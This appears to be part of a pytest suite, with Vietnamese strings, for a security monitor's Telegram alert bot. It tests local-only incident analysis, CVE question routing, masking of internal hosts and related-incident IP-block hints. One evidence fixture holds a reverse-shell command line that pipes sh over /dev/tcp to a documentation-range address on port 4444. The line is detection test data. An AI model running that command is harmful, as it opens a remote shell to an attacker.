    async with sf() as s:
        s.add(Incident(id=inc_id, title="[HIGH] High-Confidence Reverse Shell", description="x",
                       severity=IncidentSeverity.HIGH, status=IncidentStatus.OPEN, agent_id="victim",
                       risk_score=74.0, detection_evidence=REVERSE_SHELL_EVIDENCE, created_at=_now()))
        s.add(TelegramSentIncident(incident_id=inc_id, sent_at=_now(), message_id=5))
        await s.commit()
    return inc_id


@pytest.fixture
def agent_c(monkeypatch):
    """Flags as deployed, and a tripwire on every cloud entry point: incident data must stay on the host."""
    monkeypatch.setattr(settings, "TELEGRAM_AGENT_C_ENABLED", True)
    monkeypatch.setattr(settings, "AI_QA_PLAIN_ANSWERS_ENABLED", True)
    monkeypatch.setattr(settings, "AI_CVE_INTENT_ROUTER_ENABLED", True)
    monkeypatch.delenv("AI_ANALYST_FORCE_LOCAL", raising=False)
    cloud = {"calls": []}

    async def cloud_chat(messages, **kw):
        cloud["calls"].append(("chat", messages))
        return "câu trả lời của mô hình đám mây"

    async def cloud_json(*a, **kw):
        cloud["calls"].append(("analyst", a))
        raise AssertionError("Agent C must not call the cloud model")

    from app.services.ai import risk_analyst
    monkeypatch.setattr(tqa_mod, "complete", cloud_chat)
    monkeypatch.setattr(risk_analyst.gemini_client, "generate_json", cloud_json)
    monkeypatch.setattr(risk_analyst.gemini_client, "has_key", lambda: True)   # a key exists — still not used
    return cloud


async def _drain():
    """Let a background delivery (interim message first, result later) finish."""
    for _ in range(200):
        if not alerts._background:
            return
        await asyncio.sleep(0.02)


async def test_free_question_is_answered_by_local_agent_c_and_nothing_goes_to_the_cloud(sf, agent_c):
    inc = await _seed_reverse_shell(sf)
    fake = FakeTelegram()

    ok = await alerts.handle_message(sf, fake.bot(), _message("hệ thống bị cái gì vậy?", ADMIN), ADMIN)
    await _drain()

    assert ok is True and agent_c["calls"] == []                     # no cloud call of any kind
    text = fake.sent[-1]["text"]
    assert "kênh điều khiển từ xa" in text and "Detection Engine ghi nhận" not in text
    async with sf() as s:
        run = (await s.scalars(select(AIAnalysisRun).where(AIAnalysisRun.incident_id == inc))).one()
    assert run.requested_by == "telegram:admin" and run.task_type == "risk_question"
    assert (run.result or {}).get("tier") == "1"                     # answered from evidence by code, on the host
    assert "gemini" not in str(run.model_name or "").lower()


async def test_incident_question_stays_local_even_with_the_telegram_flag_off(sf, agent_c, monkeypatch):
    monkeypatch.setattr(settings, "TELEGRAM_AGENT_C_ENABLED", False)
    await _seed_reverse_shell(sf)
    fake = FakeTelegram()

    await alerts.handle_message(sf, fake.bot(), _message("sự cố này nghiêm trọng không?", ADMIN), ADMIN)

    assert agent_c["calls"] == [] and "Mức Cao" in fake.sent[-1]["text"]


async def test_analyze_button_runs_agent_c_and_explains_what_how_bad_and_what_to_do(sf, agent_c):
    inc = await _seed_reverse_shell(sf)
    fake = FakeTelegram()

    await alerts.handle_callback(sf, fake.bot(), _callback(inc, ADMIN, action="a"), ADMIN)
    await _drain()

    card = fake.sent[-1]["text"]
    assert "Chuyện gì đang xảy ra" in card and "Nguy hiểm cỡ nào" in card and "Nên làm gì" in card
    assert "1. " in card and "172.16.212.3" in card                 # ordered steps naming the real address
    assert "dữ liệu sự cố không rời máy" in card and "Model:" not in card
    assert agent_c["calls"] == []
    buttons = [b["callback_data"] for row in fake.sent[-1]["reply_markup"]["inline_keyboard"] for b in row]
    assert f"b:{inc}" in buttons and f"cm:{inc}" in buttons          # Chặn IP / Lệnh Agent offered under the card


async def test_cve_question_goes_to_agent_a_not_to_agent_c(sf, agent_c, monkeypatch):
    await _seed_reverse_shell(sf)
    seen = {}

    async def fake_public(session_factory, question, **kw):
        seen["question"] = question
        return "CVE-2010-2075: UnrealIRCd 3.2.8.1 bị cài cửa hậu."

    async def no_agent_c(*a, **kw):
        raise AssertionError("a public CVE lookup must not run the incident analyst")

    monkeypatch.setattr(tqa_mod, "answer_public_question", fake_public)
    monkeypatch.setattr(tqa_mod, "ask_agent_c", no_agent_c)
    fake = FakeTelegram()

    await alerts.handle_message(sf, fake.bot(), _message("CVE-2010-2075 là gì?", ADMIN), ADMIN)
    await _drain()

    assert seen["question"] == "CVE-2010-2075 là gì?"
    assert "cửa hậu" in fake.sent[-1]["text"] and "dữ liệu công khai" in fake.sent[-1]["text"]


@pytest.mark.parametrize("question,expected", [
    ("hệ thống bị cái gì vậy?", "incident"),
    ("sự cố này nghiêm trọng không?", "incident"),
    ("tôi nên làm gì?", "incident"),
    ("Kẻ tấn công vào bằng đường nào?", "incident"),
    ("chat room có an toàn không", "incident"),          # vague: Agent C asks back in the incident's context
    ("CVE-2010-2075 là gì?", "cve"),
    ("Lỗ hổng nào cần vá gấp?", "cve"),
    ("Máy nào đang nguy cơ cao nhất?", "cve"),
    ("Tạo luật phát hiện cho CVE-2010-2075", "rule"),
])
async def test_routing_between_agent_c_and_agent_a(sf, agent_c, question, expected):
    async with sf() as s:
        assert (await tqa_mod.decide_route(s, question, has_incident=True))["to"] == expected


async def test_no_incident_and_an_incident_question_says_so_without_any_model(sf, agent_c):
    fake = FakeTelegram()
    await alerts.handle_message(sf, fake.bot(), _message("sự cố này là gì?", ADMIN), ADMIN)
    await _drain()
    assert "chưa có sự cố" in fake.sent[-1]["text"].lower() and agent_c["calls"] == []


async def test_slow_analysis_sends_an_interim_message_then_the_result(sf, agent_c, monkeypatch):
    inc = await _seed_reverse_shell(sf)
    monkeypatch.setattr(alerts, "INTERIM_AFTER_SECONDS", 0.05)
    real = tqa_mod.ask_agent_c

    async def slow(session_factory, question, *, incident_id):
        await asyncio.sleep(0.3)                                     # stands in for the CPU-bound local model
        return await real(session_factory, question, incident_id=incident_id)

    monkeypatch.setattr(tqa_mod, "ask_agent_c", slow)
    fake = FakeTelegram()

    await alerts.handle_message(sf, fake.bot(), _message("tôi nên làm gì?", ADMIN), ADMIN)

    assert len(fake.sent) == 1 and "Đang phân tích" in fake.sent[0]["text"]     # the handler returned already
    await _drain()
    assert len(fake.sent) == 2 and "Nên làm theo thứ tự" in fake.sent[1]["text"]


async def test_agent_a_on_telegram_sends_only_the_masked_question_and_public_data(sf, agent_c, monkeypatch):
    from app.services.cve_agent import agent as cve_agent

    async def fake_evidence(db, question):
        return {"rows": 1, "sufficient": True, "missing": [], "observations": [], "citations": ["https://nvd.nist.gov/x"],
                "grounding": '[{"cve_id": "CVE-2010-2075"}]', "note": "Máy victim (192.168.0.135) có gói bị ảnh hưởng.",
                "public_note": "Có trong danh mục KEV.", "public_question": "[máy nội bộ] có dính CVE-2010-2075 không?"}

    monkeypatch.setattr(cve_agent, "gather_evidence", fake_evidence)

    out = await tqa_mod.answer_public_question(sf, "victim 192.168.0.135 có dính CVE-2010-2075 không?")

    kind, messages = agent_c["calls"][0]
    sent = " ".join(m["content"] for m in messages)
    assert kind == "chat" and "[máy nội bộ]" in sent and "CVE-2010-2075" in sent
    assert "192.168.0.135" not in sent and "victim" not in sent          # internal names never reach the model
    assert "Nguồn: https://nvd.nist.gov/x" in out and "192.168.0.135" in out   # the admin still sees the host note


async def test_alert_card_says_in_plain_words_what_kind_of_attack_it_is(sf, agent_c):
    inc = await _seed_reverse_shell(sf)
    async with sf() as s:
        incident = await s.get(Incident, inc)
    text = alerts.alert_text(incident, "172.16.212.3")
    assert "kênh điều khiển từ xa" in text and "High-Confidence Reverse Shell" in text


async def test_quick_question_buttons_are_the_four_plain_questions_and_answer_at_once(sf, agent_c):
    inc = await _seed_reverse_shell(sf)
    labels = [b["text"] for row in alerts.qa_menu_keyboard(inc)["inline_keyboard"][:2] for b in row]
    assert labels == ["❓ Sự cố này là gì?", "⚠️ Nguy hiểm cỡ nào?", "🛡️ Nên làm gì?", "🚪 Vào bằng đường nào?"]
    fake = FakeTelegram()
    for action in ("q1", "q2", "q3", "q4"):
        await alerts.handle_callback(sf, fake.bot(), _callback(inc, ADMIN, action=action, cq_id=action), ADMIN)
    await _drain()
    assert len(fake.sent) == 4 and not any("Đang phân tích" in m["text"] for m in fake.sent)   # no model wait
    assert agent_c["calls"] == []
    async with sf() as s:
        tiers = [(r.result or {}).get("tier") for r in (await s.scalars(select(AIAnalysisRun))).all()]
    assert tiers == ["1", "1", "1", "1"]


# ── Máy dự phòng không có Ollama: vẫn trả lời từ bằng chứng, nói rõ mô hình tạm không có, không sang đám mây ──

async def test_without_a_local_model_the_answer_comes_from_evidence_and_never_from_the_cloud(sf, agent_c, monkeypatch):
    from app.services.ai import risk_analyst
    from app.services.ai.ollama_json import GenerationError

    monkeypatch.setenv("AI_ANALYST_FORCE_LOCAL", "true")              # as set on the standby Manager
    local_calls = []

    async def no_ollama(*args, **kwargs):                             # what a host without Ollama does: refuse
        local_calls.append(1)
        try:
            raise httpx.ConnectError("All connection attempts failed")
        except httpx.ConnectError as exc:
            raise GenerationError(f"Ollama chat generation failed: {exc}") from exc

    monkeypatch.setattr(risk_analyst, "generate_json", no_ollama)
    inc = await _seed_reverse_shell(sf)

    # A question the intent tree cannot answer on its own, so the model would normally be asked.
    result = await tqa_mod.ask_agent_c(sf, "Vì sao nhóm vận hành ca đêm không nhận ra điều này sớm hơn hai tuần trước?",
                                       incident_id=inc)

    assert local_calls, "the question must have reached the (missing) local model"
    assert agent_c["calls"] == []                                     # no cloud call of any kind
    assert result and result["fallback_reason"] == "llm_unavailable"
    assert result["conclusion_source"] != "AI_INFERENCE"
    assert "kênh điều khiển từ xa" in result["conclusion"]            # still answered from the incident's evidence
    said = " ".join([result["conclusion"]] + [str(x) for x in result.get("limitations") or []])
    assert "tạm thời không có" in said                                # and it says the model is temporarily missing
    assert "gemini" not in str(result.get("model_name") or "").lower()


def test_unreachable_model_is_told_apart_from_a_model_error():
    from app.services.ai import risk_analyst
    from app.services.ai.ollama_json import GenerationError

    def wrapped(cause):
        try:
            raise cause
        except Exception as exc:  # noqa: BLE001
            try:
                raise GenerationError(f"Ollama chat generation failed: {exc}") from exc
            except GenerationError as final:
                return final

    assert risk_analyst._is_unreachable(wrapped(httpx.ConnectError("All connection attempts failed")))
    assert risk_analyst._is_unreachable(wrapped(ConnectionRefusedError(111, "Connection refused")))
    assert not risk_analyst._is_unreachable(GenerationError("Model output is not JSON"))
    assert not risk_analyst._is_unreachable(GenerationError("Model output was truncated at the token limit"))


# ── "Chặn IP" trên cảnh báo không ghi địa chỉ nguồn: gợi ý sự cố liên quan (cờ TELEGRAM_BLOCK_RELATED_ENABLED) ──

WEBSHELL_EVIDENCE = {       # như sự cố thật 26/12: chỉ có tiến trình, địa chỉ chỉ nằm trong dòng lệnh (không tin được)
    "process": {"pid": 4226, "parent_pid": 1749, "name": "sh", "exe_path": "/bin/dash",
                "cmdline": "sh -c AB;bash -c '0<&47-;exec 47<>/dev/tcp/198.51.100.77/4444;sh <&47 >&47 2>&47'"},
    "parent": {"pid": 1749, "name": "ircd"},
}


def _verified_shell_evidence(dst_ip, holder_parent_pid):
    return {"network": {"direction": "outbound", "attribution": "inode_verified", "dst_ip": dst_ip, "dst_port": 4444,
                        "pid": 4228, "process_name": "sh", "socket_id": "IPv4:abc",
                        "holders": [{"pid": 4227, "parent_pid": holder_parent_pid, "name": "bash"},
                                    {"pid": 4228, "parent_pid": 4227, "name": "sh"}]}}


async def _seed_raw_incident(sf, inc_id, title, evidence, *, created_at, agent_id="victim"):
    async with sf() as s:
        s.add(Incident(id=inc_id, title=title, description="x", severity=IncidentSeverity.MEDIUM,
                       status=IncidentStatus.OPEN, agent_id=agent_id, risk_score=50.0,
                       detection_evidence=evidence, created_at=created_at))
        await s.commit()


def _buttons(message):
    return [b for row in (message.get("reply_markup") or {}).get("inline_keyboard", []) for b in row]


async def test_block_on_incident_without_ip_points_to_related_incident(sf, monkeypatch):
    """Sự cố thật 26/12: bấm Chặn IP trên "Webshell Detection" (không có địa chỉ) phải chỉ sang sự cố reverse shell cùng
    chuỗi tiến trình, và nút bấm mở bước XÁC NHẬN của sự cố đó — chưa tạo lệnh chặn nào."""
    monkeypatch.setattr(settings, "TELEGRAM_BLOCK_RELATED_ENABLED", True)
    t0 = _now()
    await _seed_agent(sf)
    await _seed_raw_incident(sf, "inc_web", "[MEDIUM] Webshell Detection on Linux", WEBSHELL_EVIDENCE, created_at=t0)
    await _seed_raw_incident(sf, "inc_scan", "Network service scanning",
                             {"behavior": {"source_ip": "203.0.113.50", "classification": "scan", "evidence_id": "e9"}},
                             created_at=t0 - timedelta(seconds=5))
    await _seed_raw_incident(sf, "inc_shell", "[HIGH] High-Confidence Reverse Shell",
                             _verified_shell_evidence("203.0.113.60", 4226), created_at=t0 + timedelta(seconds=11))
    fake = FakeTelegram()

    assert await alerts.handle_callback(sf, fake.bot(), _callback("inc_web", ADMIN, action="b"), ADMIN) is True

    text = fake.sent[-1]["text"]
    assert "không ghi địa chỉ nguồn" in text and "Chưa có gì bị chặn" in text
    # cùng chuỗi tiến trình xếp trước, dù sự cố quét cổng gần hơn về thời gian
    assert text.index("203.0.113.60") < text.index("203.0.113.50")
    assert "cùng chuỗi tiến trình (PID 4226)" in text
    assert "198.51.100.77" not in text                       # địa chỉ trong dòng lệnh KHÔNG được đem ra gợi ý
    assert [b["callback_data"] for b in _buttons(fake.sent[-1])] == ["b:inc_shell", "b:inc_scan"]
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0

    # bấm nút gợi ý = bước 1 của chính sự cố có địa chỉ: hỏi xác nhận, vẫn chưa chặn
    await alerts.handle_callback(sf, fake.bot(), _callback("inc_shell", ADMIN, action="b", cq_id="cq2"), ADMIN)
    assert "Xác nhận chặn IP" in fake.sent[-1]["text"] and "203.0.113.60" in fake.sent[-1]["text"]
    assert _buttons(fake.sent[-1])[0]["callback_data"] == "bc:inc_shell"
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0


async def test_related_hint_is_off_by_default(sf):
    t0 = _now()
    await _seed_agent(sf)
    await _seed_raw_incident(sf, "inc_web", "[MEDIUM] Webshell Detection on Linux", WEBSHELL_EVIDENCE, created_at=t0)
    await _seed_raw_incident(sf, "inc_shell", "[HIGH] High-Confidence Reverse Shell",
                             _verified_shell_evidence("203.0.113.60", 4226), created_at=t0 + timedelta(seconds=11))
    fake = FakeTelegram()

    await alerts.handle_callback(sf, fake.bot(), _callback("inc_web", ADMIN, action="b"), ADMIN)

    assert "không có IP nguồn hợp lệ" in fake.sent[-1]["text"]
    assert not _buttons(fake.sent[-1])
    assert fake.answered[0].get("show_alert") is True


async def test_related_hint_ignores_other_machines_and_far_away_incidents(sf, monkeypatch):
    monkeypatch.setattr(settings, "TELEGRAM_BLOCK_RELATED_ENABLED", True)
    t0 = _now()
    await _seed_agent(sf)
    await _seed_agent(sf, "other")
    await _seed_raw_incident(sf, "inc_web", "[MEDIUM] Webshell Detection on Linux", WEBSHELL_EVIDENCE, created_at=t0)
    await _seed_raw_incident(sf, "inc_old", "Network service scanning",
                             {"behavior": {"source_ip": "203.0.113.50", "classification": "scan"}},
                             created_at=t0 - timedelta(minutes=30))                      # ngoài 10 phút
    await _seed_raw_incident(sf, "inc_other", "[HIGH] High-Confidence Reverse Shell",
                             _verified_shell_evidence("203.0.113.60", 4226),
                             created_at=t0 + timedelta(seconds=5), agent_id="other")     # máy khác
    await _seed_raw_incident(sf, "inc_noip2", "High Risk Threat Spike", {}, created_at=t0 + timedelta(seconds=9))
    fake = FakeTelegram()

    await alerts.handle_callback(sf, fake.bot(), _callback("inc_web", ADMIN, action="b"), ADMIN)

    text = fake.sent[-1]["text"]
    assert "không có IP nguồn hợp lệ" in text and "203.0.113" not in text
    assert not _buttons(fake.sent[-1])
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0
